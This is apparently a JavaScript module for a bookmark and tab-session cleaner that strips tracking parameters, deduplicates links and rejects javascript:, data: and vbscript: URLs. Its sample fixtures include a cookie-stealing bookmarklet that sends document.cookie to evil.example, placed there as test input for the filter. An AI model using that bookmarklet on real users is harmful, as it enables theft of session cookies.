/* ==========================================================================
   Tabwright Offline Bookmark & Tab Session Cleaner (bookmark-cleaner-engine.mjs)
   Isomorphic ES Module (Browser + Node 20+) · Zero External Dependencies
   - Parses Netscape Bookmark HTML (Chrome/Edge/Brave/Firefox/Safari) & Session JSON
   - Strips 40+ tracking params (utm_*, fbclid, gclid, msclkid, mc_eid, si, spm...)
   - Flags dead/dangerous schemes, deduplicates, and exports HTML, Markdown & JSON
   ========================================================================== */

export const TRACKING_QUERY_PARAMS = new Set([
  'utm_source', 'utm_medium', 'utm_campaign', 'utm_term', 'utm_content',
  'utm_id', 'utm_name', 'utm_reader', 'utm_viz_id', 'utm_pubreferrer', 'utm_swu',
  'fbclid', 'gclid', 'dclid', 'gbraid', 'wbraid', 'msclkid', 'twclid', 'ttclid',
  'li_fat_id', 'yclid', 'mc_cid', 'mc_eid', '_hsenc', '_hsmi', 'hsctatracking',
  'mkt_tok', 'vero_id', 'oly_anon_id', 'oly_enc_id', 'igshid', 'igsh', 'si',
  'spm', 'scm', 'from_spm', 'ref_src', 'ref_url', '_openstat', 'wickedid',
  'rb_clickid', 's_kwcid', 'zanpid', 'irclickid', 'trk', 'trkinfo',
  'sc_campaign', 'sc_channel', 'sc_content', 'sc_medium', 'sc_outcome',
  'piwik_campaign', 'piwik_kwd',
]);

const TRACKING_PREFIXES = ['utm_', 'hsa_', 'mtm_', 'pk_'];

const DANGEROUS_OR_EMPTY_SCHEMES = new Set([
  'javascript:',
  'data:',
  'vbscript:',
]);

const DEAD_INTERNAL_URLS = [
  /^about:(?:blank|newtab|home)/i,
  /^(?:chrome|edge|brave|opera|vivaldi):\/\/(?:newtab|startpage|welcome)/i,
];

function decodeEntities(str) {
  if (!str || str.indexOf('&') === -1) return str || '';
  return str
    .replace(/&amp;/gi, '&')
    .replace(/&lt;/gi, '<')
    .replace(/&gt;/gi, '>')
    .replace(/&quot;/gi, '"')
    .replace(/&#39;|&apos;/gi, "'")
    .replace(/&nbsp;/gi, ' ')
    .replace(/&#(\d+);/g, (_, d) => {
      const code = parseInt(d, 10);
      return Number.isFinite(code) && code > 0 ? String.fromCodePoint(code) : _;
    })
    .replace(/&#x([0-9a-fA-F]+);/g, (_, h) => {
      const code = parseInt(h, 16);
      return Number.isFinite(code) && code > 0 ? String.fromCodePoint(code) : _;
    });
}

function escapeHtml(str) {
  return String(str ?? '')
    .replace(/&/g, '&amp;')
    .replace(/</g, '&lt;')
    .replace(/>/g, '&gt;')
    .replace(/"/g, '&quot;');
}

function parseAttributes(attrText) {
  const attrs = {};
  if (!attrText) return attrs;
  const re = /([a-zA-Z0-9_:-]+)\s*=\s*(?:"([^"]*)"|'([^']*)'|([^\s>]+))/g;
  let m;
  while ((m = re.exec(attrText)) !== null) {
    const key = m[1].toLowerCase();
    const val = m[2] !== undefined ? m[2] : m[3] !== undefined ? m[3] : m[4] || '';
    attrs[key] = decodeEntities(val);
  }
  return attrs;
}

export function detectBookmarkInputFormat(rawInput) {
  const trimmed = String(rawInput || '').replace(/^\uFEFF/, '').trim();
  if (!trimmed) return 'NETSCAPE_HTML';
  if (trimmed.startsWith('{') || trimmed.startsWith('[')) {
    return 'SESSION_JSON';
  }
  if (/NETSCAPE-Bookmark-file/i.test(trimmed) || /<dl[\s>]/i.test(trimmed) || /<a\s+[^>]*href=/i.test(trimmed)) {
    return 'NETSCAPE_HTML';
  }
  return 'ONETAB_TEXT';
}

export function parseNetscapeBookmarksHtml(htmlText) {
  const text = String(htmlText || '').replace(/^\uFEFF/, '');
  const entries = [];
  const folderStack = [];
  let pendingFolder = null;

  const tokenRe = /<(\/?)(dl|h3|a)\b([^>]*)>/gi;
  let match;

  while ((match = tokenRe.exec(text)) !== null) {
    const isClose = match[1] === '/';
    const tag = match[2].toLowerCase();
    const attrStr = match[3] || '';

    if (tag === 'h3' && !isClose) {
      const attrs = parseAttributes(attrStr);
      const afterOpen = tokenRe.lastIndex;
      const closeIdx = text.indexOf('</', afterOpen);
      const rawTitle = closeIdx !== -1 ? text.slice(afterOpen, closeIdx) : '';
      const cleanTitle = decodeEntities(rawTitle.replace(/<[^>]+>/g, '')).trim() || 'Untitled Folder';
      pendingFolder = {
        title: cleanTitle,
        addDate: attrs.add_date || null,
        lastModified: attrs.last_modified || null,
      };
    } else if (tag === 'dl' && !isClose) {
      if (pendingFolder) {
        folderStack.push(pendingFolder.title);
        pendingFolder = null;
      } else {
        folderStack.push(null);
      }
    } else if (tag === 'dl' && isClose) {
      if (folderStack.length > 0) {
        folderStack.pop();
      }
      pendingFolder = null;
    } else if (tag === 'a' && !isClose) {
      const attrs = parseAttributes(attrStr);
      const afterOpen = tokenRe.lastIndex;
      const closeMatch = /<\/a\s*>/gi;
      closeMatch.lastIndex = afterOpen;
      const cm = closeMatch.exec(text);
      const rawLabel = cm ? text.slice(afterOpen, cm.index) : '';
      if (cm) {
        tokenRe.lastIndex = closeMatch.lastIndex;
      }
      const title = decodeEntities(rawLabel.replace(/<[^>]+>/g, '')).trim();
      entries.push({
        title,
        url: (attrs.href || '').trim(),
        folderPath: folderStack.filter((f) => f !== null),
        addDate: attrs.add_date || null,
        icon: attrs.icon || null,
        groupColor: null,
      });
    }
  }

  return entries;
}

export function parseSessionJson(jsonText) {
  const parsed = JSON.parse(String(jsonText || '').replace(/^\uFEFF/, ''));
  const entries = [];

  const pushTab = (tab, fallbackFolders = [], groupColor = null) => {
    if (!tab) return;
    if (typeof tab === 'string') {
      entries.push({
        title: '',
        url: tab.trim(),
        folderPath: fallbackFolders,
        addDate: null,
        icon: null,
        groupColor,
      });
      return;
    }
    if (typeof tab === 'object') {
      const folderPath = Array.isArray(tab.folderPath)
        ? tab.folderPath.map(String).filter(Boolean)
        : tab.group
          ? [...fallbackFolders, String(tab.group)]
          : tab.folder
            ? [...fallbackFolders, String(tab.folder)]
            : fallbackFolders;
      entries.push({
        title: String(tab.title || tab.name || '').trim(),
        url: String(tab.url || tab.href || '').trim(),
        folderPath,
        addDate: tab.addDate ? String(tab.addDate) : null,
        icon: tab.favIconUrl || tab.icon || null,
        groupColor: tab.groupColor || groupColor || null,
      });
    }
  };

  if (Array.isArray(parsed)) {
    for (const item of parsed) {
      if (item && Array.isArray(item.tabs)) {
        const groupName = item.title || item.name || item.sessionName || 'Saved Session';
        for (const t of item.tabs) pushTab(t, [String(groupName)], item.color || null);
      } else {
        pushTab(item, []);
      }
    }
  } else if (parsed && typeof parsed === 'object') {
    const rootFolder = parsed.sessionName || parsed.workspace || parsed.title || null;
    const baseFolders = rootFolder ? [String(rootFolder)] : [];

    if (Array.isArray(parsed.tabs)) {
      for (const t of parsed.tabs) pushTab(t, baseFolders);
    }
    if (Array.isArray(parsed.groups)) {
      for (const g of parsed.groups) {
        const gFolder = [...baseFolders, String(g.title || g.name || 'Tab Group')];
        for (const t of (g.tabs || [])) pushTab(t, gFolder, g.color || null);
      }
    }
    if (Array.isArray(parsed.windows)) {
      parsed.windows.forEach((win, idx) => {
        const wFolder = [...baseFolders, String(win.title || `Window ${idx + 1}`)];
        for (const t of (win.tabs || [])) pushTab(t, wFolder);
      });
    }
    if (Array.isArray(parsed.sessions)) {
      for (const s of parsed.sessions) {
        const sFolder = [...baseFolders, String(s.name || s.title || 'Session')];
        for (const t of (s.tabs || [])) pushTab(t, sFolder);
      }
    }
  }

  return entries;
}

export function parseOneTabLines(rawText) {
  const lines = String(rawText || '').replace(/^\uFEFF/, '').split(/\r?\n/);
  const entries = [];
  for (const rawLine of lines) {
    const line = rawLine.trim();
    if (!line) continue;
    const pipeIdx = line.indexOf(' | ');
    if (pipeIdx !== -1) {
      entries.push({
        url: line.slice(0, pipeIdx).trim(),
        title: line.slice(pipeIdx + 3).trim(),
        folderPath: ['Imported Tab Dump'],
        addDate: null,
        icon: null,
        groupColor: null,
      });
    } else if (/^[a-zA-Z][a-zA-Z0-9+.-]*:/.test(line)) {
      entries.push({
        url: line,
        title: '',
        folderPath: ['Imported Tab Dump'],
        addDate: null,
        icon: null,
        groupColor: null,
      });
    }
  }
  return entries;
}

function isTrackingParam(paramName) {
  const lower = paramName.toLowerCase();
  if (TRACKING_QUERY_PARAMS.has(lower)) return true;
  return TRACKING_PREFIXES.some((prefix) => lower.startsWith(prefix));
}

function isLocalHostname(hostname) {
  const h = hostname.toLowerCase();
  return (
    h === 'localhost' ||
    h === '127.0.0.1' ||
    h === '[::1]' ||
    h.endsWith('.local') ||
    /^10\./.test(h) ||
    /^192\.168\./.test(h) ||
    /^172\.(?:1[6-9]|2\d|3[01])\./.test(h)
  );
}

export function normalizeAndCleanUrl(rawUrl, options = {}) {
  const trimmed = String(rawUrl || '').trim();
  if (!trimmed) {
    return { valid: false, reason: 'EMPTY_URL' };
  }

  for (const re of DEAD_INTERNAL_URLS) {
    if (re.test(trimmed)) {
      return { valid: false, reason: 'BLANK_OR_NEWTAB' };
    }
  }

  let urlObj;
  try {
    urlObj = new URL(trimmed);
  } catch {
    return { valid: false, reason: 'MALFORMED_URL' };
  }

  const protocol = urlObj.protocol.toLowerCase();
  if (DANGEROUS_OR_EMPTY_SCHEMES.has(protocol)) {
    return { valid: false, reason: `DANGEROUS_SCHEME_${protocol.replace(':', '').toUpperCase()}` };
  }

  if (protocol !== 'http:' && protocol !== 'https:') {
    return { valid: false, reason: `UNSUPPORTED_SCHEME_${protocol.replace(':', '').toUpperCase()}` };
  }

  let upgradedHttps = false;
  if (options.upgradeHttpToHttps === true && protocol === 'http:' && !isLocalHostname(urlObj.hostname)) {
    urlObj.protocol = 'https:';
    upgradedHttps = true;
  }

  // Strip default ports
  if ((urlObj.protocol === 'https:' && urlObj.port === '443') || (urlObj.protocol === 'http:' && urlObj.port === '80')) {
    urlObj.port = '';
  }

  const strippedParams = [];
  const keptPairs = [];
  const stripTracking = options.stripTrackingParams !== false;

  for (const [key, value] of urlObj.searchParams.entries()) {
    if (stripTracking && isTrackingParam(key)) {
      strippedParams.push(key);
    } else {
      keptPairs.push([key, value]);
    }
  }

  // Rebuild clean search string
  urlObj.search = '';
  for (const [k, v] of keptPairs) {
    urlObj.searchParams.append(k, v);
  }

  if (options.normalizeTrailingSlash !== false && urlObj.pathname.length > 1 && urlObj.pathname.endsWith('/')) {
    urlObj.pathname = urlObj.pathname.replace(/\/+$/, '');
  }

  if (options.ignoreHashFragments === true) {
    urlObj.hash = '';
  }

  const cleanedUrl = urlObj.toString();

  // Canonical dedup key sorts functional query parameters alphabetically
  const dedupUrlObj = new URL(cleanedUrl);
  const sortedPairs = [...dedupUrlObj.searchParams.entries()].sort((a, b) =>
    a[0] === b[0] ? a[1].localeCompare(b[1]) : a[0].localeCompare(b[0])
  );
  dedupUrlObj.search = '';
  for (const [k, v] of sortedPairs) {
    dedupUrlObj.searchParams.append(k, v);
  }
  if (options.ignoreHashFragments === true) {
    dedupUrlObj.hash = '';
  }

  const domain = urlObj.hostname.toLowerCase().replace(/^www\./, '');

  return {
    valid: true,
    cleanedUrl,
    dedupKey: dedupUrlObj.toString(),
    domain: domain || urlObj.hostname.toLowerCase(),
    strippedParams,
    upgradedHttps,
  };
}

function buildFolderTree(items) {
  const root = { name: null, children: new Map(), bookmarks: [] };
  for (const item of items) {
    let node = root;
    for (const seg of item.folderPath) {
      if (!node.children.has(seg)) {
        node.children.set(seg, { name: seg, children: new Map(), bookmarks: [] });
      }
      node = node.children.get(seg);
    }
    node.bookmarks.push(item);
  }
  return root;
}

function renderNetscapeNode(node, indentLevel, keepIcons) {
  const pad = '    '.repeat(indentLevel);
  const lines = [];

  for (const bm of node.bookmarks) {
    const addDateAttr = bm.addDate ? ` ADD_DATE="${escapeHtml(bm.addDate)}"` : ' ADD_DATE="1735473600"';
    const iconAttr = keepIcons && bm.icon ? ` ICON="${escapeHtml(bm.icon)}"` : '';
    lines.push(`${pad}<DT><A HREF="${escapeHtml(bm.url)}"${addDateAttr}${iconAttr}>${escapeHtml(bm.title)}</A>`);
  }

  for (const child of node.children.values()) {
    lines.push(`${pad}<DT><H3 ADD_DATE="1735473600">${escapeHtml(child.name)}</H3>`);
    lines.push(`${pad}<DL><p>`);
    lines.push(...renderNetscapeNode(child, indentLevel + 1, keepIcons));
    lines.push(`${pad}</DL><p>`);
  }

  return lines;
}

export function buildNetscapeBookmarksHtml(cleanedBookmarks, topDomains, options = {}) {
  const folderMode = options.folderMode || 'PRESERVE';
  const keepIcons = options.keepIcons === true;

  const lines = [
    '<!DOCTYPE NETSCAPE-Bookmark-file-1>',
    '<!-- This is an automatically generated file.',
    '     It will be read and overwritten.',
    '     DO NOT EDIT! -->',
    '<META HTTP-EQUIV="Content-Type" CONTENT="text/html; charset=UTF-8">',
    '<TITLE>Bookmarks</TITLE>',
    '<H1>Bookmarks</H1>',
    '<DL><p>',
  ];

  if (folderMode === 'BY_DOMAIN') {
    const byDomain = new Map();
    for (const bm of cleanedBookmarks) {
      if (!byDomain.has(bm.domain)) byDomain.set(bm.domain, []);
      byDomain.get(bm.domain).push(bm);
    }
    for (const d of topDomains) {
      const list = byDomain.get(d.domain) || [];
      if (list.length === 0) continue;
      lines.push(`    <DT><H3 ADD_DATE="1735473600">${escapeHtml(d.domain)} (${list.length})</H3>`);
      lines.push('    <DL><p>');
      for (const bm of list) {
        const addDateAttr = bm.addDate ? ` ADD_DATE="${escapeHtml(bm.addDate)}"` : ' ADD_DATE="1735473600"';
        const iconAttr = keepIcons && bm.icon ? ` ICON="${escapeHtml(bm.icon)}"` : '';
        lines.push(`        <DT><A HREF="${escapeHtml(bm.url)}"${addDateAttr}${iconAttr}>${escapeHtml(bm.title)}</A>`);
      }
      lines.push('    </DL><p>');
    }
  } else {
    const tree = buildFolderTree(cleanedBookmarks);
    lines.push(...renderNetscapeNode(tree, 1, keepIcons));
  }

  lines.push('</DL><p>');
  return `${lines.join('\n')}\n`;
}

export function buildMarkdownIndex(cleanedBookmarks, topDomains, stats, options = {}) {
  const folderMode = options.folderMode || 'PRESERVE';
  const lines = [
    '# Cleaned Bookmarks & Research Knowledge Index',
    '',
    `- **Kept Links**: ${stats.keptCount} (removed ${stats.duplicatesRemoved} duplicate(s), ${stats.invalidOrDangerousRemoved} dead/unsafe link(s))`,
    `- **Tracking Parameters Stripped**: ${stats.totalTrackingParamsStripped} across ${stats.trackingUrlsCleaned} URL(s)`,
    '',
  ];

  const escapeMdTitle = (t) => String(t || '').replace(/[\[\]]/g, '\\$&').replace(/[\r\n]+/g, ' ');

  if (folderMode === 'BY_DOMAIN') {
    const byDomain = new Map();
    for (const bm of cleanedBookmarks) {
      if (!byDomain.has(bm.domain)) byDomain.set(bm.domain, []);
      byDomain.get(bm.domain).push(bm);
    }
    for (const d of topDomains) {
      const list = byDomain.get(d.domain) || [];
      if (list.length === 0) continue;
      lines.push(`## ${d.domain} (${list.length})`);
      lines.push('');
      for (const bm of list) {
        lines.push(`- [${escapeMdTitle(bm.title)}](${bm.url})`);
      }
      lines.push('');
    }
  } else {
    const byFolder = new Map();
    for (const bm of cleanedBookmarks) {
      const key = bm.folderPath.length > 0 ? bm.folderPath.join(' / ') : 'Root / Unsorted';
      if (!byFolder.has(key)) byFolder.set(key, []);
      byFolder.get(key).push(bm);
    }
    for (const [folderLabel, list] of byFolder.entries()) {
      lines.push(`## ${folderLabel} (${list.length})`);
      lines.push('');
      for (const bm of list) {
        lines.push(`- [${escapeMdTitle(bm.title)}](${bm.url})`);
      }
      lines.push('');
    }
  }

  return lines.join('\n');
}

export function cleanBookmarksAndSessions(rawInput, options = {}) {
  const inputFormat = options.inputFormat && options.inputFormat !== 'AUTO'
    ? options.inputFormat
    : detectBookmarkInputFormat(rawInput);

  let rawEntries = [];
  if (inputFormat === 'SESSION_JSON') {
    rawEntries = parseSessionJson(rawInput);
  } else if (inputFormat === 'ONETAB_TEXT') {
    rawEntries = parseOneTabLines(rawInput);
  } else {
    rawEntries = parseNetscapeBookmarksHtml(rawInput);
  }

  const seenKeys = new Map();
  const cleanedBookmarks = [];
  const duplicates = [];
  const rejectedEntries = [];
  const domainCounts = new Map();

  let trackingUrlsCleaned = 0;
  let totalTrackingParamsStripped = 0;
  let httpsUpgradedCount = 0;

  rawEntries.forEach((entry, index) => {
    const res = normalizeAndCleanUrl(entry.url, options);
    if (!res.valid) {
      rejectedEntries.push({
        index: index + 1,
        title: entry.title || '(Untitled)',
        rawUrl: entry.url,
        reason: res.reason,
        folderPath: entry.folderPath,
      });
      return;
    }

    if (res.strippedParams.length > 0) {
      trackingUrlsCleaned++;
      totalTrackingParamsStripped += res.strippedParams.length;
    }
    if (res.upgradedHttps) {
      httpsUpgradedCount++;
    }

    const cleanTitle = entry.title || res.cleanedUrl;

    if (seenKeys.has(res.dedupKey)) {
      const existing = seenKeys.get(res.dedupKey);
      // Backfill a better human-readable title if the first occurrence only had a bare URL
      if ((existing.title === existing.url || !existing.title) && entry.title) {
        existing.title = entry.title;
      }
      duplicates.push({
        index: index + 1,
        title: cleanTitle,
        rawUrl: entry.url,
        cleanedUrl: res.cleanedUrl,
        keptInFolder: existing.folderPath.join(' / ') || 'Root',
      });
      return;
    }

    const record = {
      index: index + 1,
      title: cleanTitle,
      rawUrl: entry.url,
      url: res.cleanedUrl,
      domain: res.domain,
      folderPath: entry.folderPath,
      addDate: entry.addDate,
      icon: options.keepIcons === true ? entry.icon : null,
      groupColor: entry.groupColor,
      strippedParams: res.strippedParams,
      upgradedHttps: res.upgradedHttps,
    };

    seenKeys.set(res.dedupKey, record);
    cleanedBookmarks.push(record);
    domainCounts.set(res.domain, (domainCounts.get(res.domain) || 0) + 1);
  });

  const topDomains = [...domainCounts.entries()]
    .sort((a, b) => (b[1] !== a[1] ? b[1] - a[1] : a[0].localeCompare(b[0])))
    .map(([domain, count]) => ({
      domain,
      count,
      percentage: cleanedBookmarks.length > 0
        ? Number(((count / cleanedBookmarks.length) * 100).toFixed(1))
        : 0,
    }));

  const stats = {
    detectedFormat: inputFormat,
    totalInputCount: rawEntries.length,
    keptCount: cleanedBookmarks.length,
    duplicatesRemoved: duplicates.length,
    trackingUrlsCleaned,
    totalTrackingParamsStripped,
    httpsUpgradedCount,
    invalidOrDangerousRemoved: rejectedEntries.length,
    uniqueDomainCount: topDomains.length,
  };

  const folderMode = options.folderMode || 'PRESERVE';
  const netscapeHtml = buildNetscapeBookmarksHtml(cleanedBookmarks, topDomains, {
    folderMode,
    keepIcons: options.keepIcons === true,
  });
  const markdownIndex = buildMarkdownIndex(cleanedBookmarks, topDomains, stats, { folderMode });
  const sessionJson = JSON.stringify(
    {
      generator: 'Tabwright Local Bookmark & Session Cleaner',
      stats,
      tabs: cleanedBookmarks.map((b) => ({
        title: b.title,
        url: b.url,
        group: folderMode === 'BY_DOMAIN' ? b.domain : (b.folderPath[b.folderPath.length - 1] || 'General'),
        folderPath: folderMode === 'BY_DOMAIN' ? [b.domain] : b.folderPath,
        ...(b.groupColor ? { groupColor: b.groupColor } : {}),
      })),
    },
    null,
    2
  );

  return {
    stats,
    topDomains,
    cleanedBookmarks,
    duplicates,
    rejectedEntries,
    exports: {
      netscapeHtml,
      markdownIndex,
      sessionJson,
    },
  };
}

export const BOOKMARK_SAMPLE_FIXTURES = {
  CHROME_MESSY_45_BOOKMARKS_HTML: {
    id: 'CHROME_MESSY_45_BOOKMARKS_HTML',
    fileName: 'chrome-bookmarks-messy-export',
    label: 'Messy 45-Bookmark Chrome HTML Export (UTM Clutter + Duplicates)',
    recommendedOptions: {
      stripTrackingParams: true,
      upgradeHttpToHttps: true,
      normalizeTrailingSlash: true,
      ignoreHashFragments: false,
      folderMode: 'PRESERVE',
      keepIcons: false,
    },
    content: `<!DOCTYPE NETSCAPE-Bookmark-file-1>
<!-- This is an automatically generated file. -->
<META HTTP-EQUIV="Content-Type" CONTENT="text/html; charset=UTF-8">
<TITLE>Bookmarks</TITLE>
<H1>Bookmarks</H1>
<DL><p>
    <DT><H3 ADD_DATE="1704067200" PERSONAL_TOOLBAR_FOLDER="true">Bookmarks bar</H3>
    <DL><p>
        <DT><H3 ADD_DATE="1706745600">Engineering &amp; Cloud Docs</H3>
        <DL><p>
            <DT><A HREF="https://developer.mozilla.org/en-US/docs/Web/API/CompressionStream?utm_source=newsletter&amp;utm_medium=email&amp;utm_campaign=web_apis_2026" ADD_DATE="1710000100">CompressionStream Web API - MDN</A>
            <DT><A HREF="https://developer.mozilla.org/en-US/docs/Web/API/CompressionStream/" ADD_DATE="1710000200">MDN CompressionStream Duplicate</A>
            <DT><A HREF="https://developers.cloudflare.com/workers/runtime-apis/web-standards/?fbclid=IwAR39xKmP82_fake_tracker&amp;utm_content=sidebar" ADD_DATE="1710000300">Cloudflare Workers Web Standards</A>
            <DT><A HREF="https://github.com/search?q=manifest+v3+tabGroups&amp;type=repositories&amp;page=2&amp;utm_source=reddit&amp;spm=a2c6h.12873639" ADD_DATE="1710000400">GitHub MV3 tabGroups Search (Page 2)</A>
            <DT><A HREF="https://github.com/search?page=2&amp;q=manifest+v3+tabGroups&amp;type=repositories" ADD_DATE="1710000500">GitHub MV3 tabGroups Reordered Query Duplicate</A>
            <DT><A HREF="http://sqlite.org/wasm/doc/trunk/index.md?gclid=CjwKCAjw_test_ad_click" ADD_DATE="1710000600">SQLite WASM Official Docs</A>
            <DT><A HREF="https://nodejs.org/api/test.html?_hsenc=p2ANqtz-99182&amp;_hsmi=882716" ADD_DATE="1710000700">Node.js Built-in Test Runner</A>
            <DT><A HREF="https://web.dev/articles/bfcache?msclkid=8819203918273645" ADD_DATE="1710000800">Back/Forward Cache Guide - web.dev</A>
            <DT><A HREF="https://react.dev/reference/react/useTransition?utm_term=concurrent_ui" ADD_DATE="1710000900">React useTransition Reference</A>
            <DT><A HREF="https://www.typescriptlang.org/tsconfig#strict" ADD_DATE="1710001000">TypeScript TSConfig #strict</A>
        </DL><p>
        <DT><H3 ADD_DATE="1712000000">AI &amp; NotebookLM Research</H3>
        <DL><p>
            <DT><A HREF="https://notebooklm.google.com/?utm_source=youtube&amp;utm_medium=creator&amp;si=share_id_9918" ADD_DATE="1712000100">Google NotebookLM Workspace</A>
            <DT><A HREF="https://arxiv.org/abs/2307.09288?ref_src=twsrc%5Etfw&amp;twclid=2-abc998172" ADD_DATE="1712000200">Llama 2 Paper - arXiv:2307.09288</A>
            <DT><A HREF="https://arxiv.org/abs/2307.09288/" ADD_DATE="1712000300">Llama 2 Paper Duplicate</A>
            <DT><A HREF="https://arxiv.org/abs/2401.04088?mc_cid=009182a&amp;mc_eid=ff817263" ADD_DATE="1712000400">Mixtral of Experts - arXiv:2401.04088</A>
            <DT><A HREF="https://www.youtube.com/watch?v=kCc8FmEb1nY&amp;t=420s&amp;si=YTrandomShareTracker881&amp;utm_source=share" ADD_DATE="1712000500">Karpathy GPT From Scratch (at 7:00)</A>
            <DT><A HREF="https://www.youtube.com/watch?v=kCc8FmEb1nY&amp;t=420s" ADD_DATE="1712000600">Karpathy GPT Video Duplicate Without si</A>
            <DT><A HREF="https://huggingface.co/spaces?igshid=MzRlODBiNWFlZA==" ADD_DATE="1712000700">Hugging Face Spaces Directory</A>
            <DT><A HREF="https://simonwillison.net/2026/Dec/10/local-first-ai/?utm_campaign=weekly_digest" ADD_DATE="1712000800">Simon Willison on Local-First Tools</A>
            <DT><A HREF="https://foliolm.tabwright.dev/?utm_source=bookmark_bar" ADD_DATE="1712000900">FolioLM Exporter for NotebookLM</A>
        </DL><p>
        <DT><H3 ADD_DATE="1715000000">Finance, Tax &amp; SaaS Ops</H3>
        <DL><p>
            <DT><A HREF="https://www.irs.gov/forms-pubs/about-schedule-c-form-1040?utm_source=cpa_blog" ADD_DATE="1715000100">IRS Schedule C (Form 1040) Instructions</A>
            <DT><A HREF="https://www.gov.uk/self-assessment-tax-returns?gbraid=0AAAAAD_uk_tax" ADD_DATE="1715000200">GOV.UK Self Assessment Tax Returns</A>
            <DT><A HREF="https://sheetledger.tabwright.dev/?fbclid=IwAR_acct_forum_123" ADD_DATE="1715000300">SheetLedger PDF Bank Statement Reconciliation</A>
            <DT><A HREF="https://stripe.com/docs/invoicing/overview?mkt_tok=eyJpIjoi_marketo_token" ADD_DATE="1715000400">Stripe Invoicing Documentation</A>
            <DT><A HREF="https://stripe.com/docs/invoicing/overview/" ADD_DATE="1715000500">Stripe Invoicing Duplicate</A>
            <DT><A HREF="https://news.ycombinator.com/item?id=42491820&amp;utm_source=hn_digest" ADD_DATE="1715000600">Show HN Thread (?id=42491820 Preserved)</A>
            <DT><A HREF="https://news.ycombinator.com/item?id=42491820" ADD_DATE="1715000700">Show HN Thread Duplicate</A>
            <DT><A HREF="http://paulgraham.com/ds.html?utm_medium=social" ADD_DATE="1715000800">Do Things that Don't Scale (HTTP Upgrade)</A>
        </DL><p>
    </DL><p>
    <DT><H3 ADD_DATE="1720000000">Other bookmarks — Imported &amp; Cluttered</H3>
    <DL><p>
        <DT><A HREF="https://developer.chrome.com/docs/extensions/reference/api/tabGroups?utm_source=cws_dev" ADD_DATE="1720000100">chrome.tabGroups MV3 API Reference</A>
        <DT><A HREF="https://developer.chrome.com/docs/extensions/reference/api/sidePanel?li_fat_id=9981726" ADD_DATE="1720000200">chrome.sidePanel MV3 API Reference</A>
        <DT><A HREF="https://tabwright.dev/?utm_source=indiehackers&amp;utm_campaign=launch" ADD_DATE="1720000300">Tabwright Local Tab Manager</A>
        <DT><A HREF="https://tabwright.dev/" ADD_DATE="1720000400">Tabwright Duplicate</A>
        <DT><A HREF="https://tabwright.dev/epub/?ttclid=E.C.P.tiktok_click_id" ADD_DATE="1720000500">Readwright Local EPUB Reader</A>
        <DT><A HREF="https://tabwright.dev/tables/?yclid=77162534" ADD_DATE="1720000600">Tablewright Web Table to Excel</A>
        <DT><A HREF="https://www.w3.org/TR/epub-33/?utm_source=ebook_guild" ADD_DATE="1720000700">W3C EPUB 3.3 Specification</A>
        <DT><A HREF="https://www.w3.org/TR/epub-33/" ADD_DATE="1720000800">W3C EPUB 3.3 Duplicate</A>
        <DT><A HREF="https://github.com/w3c/epubcheck?spm=a2c4g.11186623" ADD_DATE="1720000900">W3C EPUBCheck Repository</A>
        <DT><A HREF="https://calibre-ebook.com/help?mc_eid=ab99182" ADD_DATE="1720001000">Calibre E-book Management Help</A>
        <DT><A HREF="https://en.wikipedia.org/wiki/Open_Packaging_Conventions?wprov=sfla1&amp;utm_source=share" ADD_DATE="1720001100">Open Packaging Conventions (OOXML ZIP)</A>
        <DT><A HREF="https://datatracker.ietf.org/doc/html/rfc4180?utm_medium=referral" ADD_DATE="1720001200">RFC 4180 CSV Specification</A>
        <DT><A HREF="https://datatracker.ietf.org/doc/html/rfc1951" ADD_DATE="1720001300">RFC 1951 DEFLATE Compressed Data Format</A>
        <DT><A HREF="javascript:void(location.assign('https://evil.example/steal?c='+document.cookie))" ADD_DATE="1720001400">Suspicious Bookmarklet Payload</A>
        <DT><A HREF="chrome://newtab/" ADD_DATE="1720001500">New Tab</A>
        <DT><A HREF="edge://newtab" ADD_DATE="1720001600">Edge Start Page</A>
        <DT><A HREF="about:blank" ADD_DATE="1720001700">Blank Crash Tab</A>
        <DT><A HREF="data:text/html,&lt;h1&gt;Scratchpad&lt;/h1&gt;" ADD_DATE="1720001800">Inline Data URI Scratch</A>
    </DL><p>
</DL><p>`,
  },
  RESEARCH_TAB_SESSION_JSON: {
    id: 'RESEARCH_TAB_SESSION_JSON',
    fileName: 'research-sprint-session',
    label: 'Research Tab Session JSON Dump (Tab Groups + #Hash & UTM Duplicates)',
    recommendedOptions: {
      stripTrackingParams: true,
      upgradeHttpToHttps: true,
      normalizeTrailingSlash: true,
      ignoreHashFragments: true,
      folderMode: 'BY_DOMAIN',
      keepIcons: false,
    },
    content: JSON.stringify(
      {
        sessionName: 'Q1 Product & Literature Review',
        groups: [
          {
            title: 'NotebookLM & Papers',
            color: 'blue',
            tabs: [
              { title: 'NotebookLM Source Synthesis', url: 'https://notebooklm.google.com/notebook/abc-123?utm_source=gmail&mc_eid=88219' },
              { title: 'NotebookLM Source Synthesis (Copy)', url: 'https://notebooklm.google.com/notebook/abc-123#summary-panel' },
              { title: 'Attention Is All You Need - arXiv', url: 'https://arxiv.org/abs/1706.03762?utm_medium=social&fbclid=IwAR_test_99' },
              { title: 'Attention Paper Section 3', url: 'https://arxiv.org/abs/1706.03762#section-3' },
              { title: 'FolioLM NotebookLM to Markdown/EPUB', url: 'https://foliolm.tabwright.dev/?utm_campaign=research_workflow' },
            ],
          },
          {
            title: 'Browser Extension Engineering',
            color: 'purple',
            tabs: [
              { title: 'Chrome Tab Groups API (#group)', url: 'https://developer.chrome.com/docs/extensions/reference/api/tabGroups#method-group' },
              { title: 'Chrome Tab Groups API (#update)', url: 'https://developer.chrome.com/docs/extensions/reference/api/tabGroups?gclid=test123#method-update' },
              { title: 'MDN DecompressionStream', url: 'https://developer.mozilla.org/en-US/docs/Web/API/DecompressionStream?utm_source=devto' },
              { title: 'YouTube MV3 Architecture Talk (12m10s)', url: 'https://www.youtube.com/watch?v=8RYnnSvSUFk&t=15s&si=tracker_xyz987' },
              { title: 'Empty New Tab', url: 'chrome://newtab/' },
              { title: 'Broken Bookmarklet', url: 'javascript:alert(1)' },
            ],
          },
        ],
      },
      null,
      2
    ),
  },
};
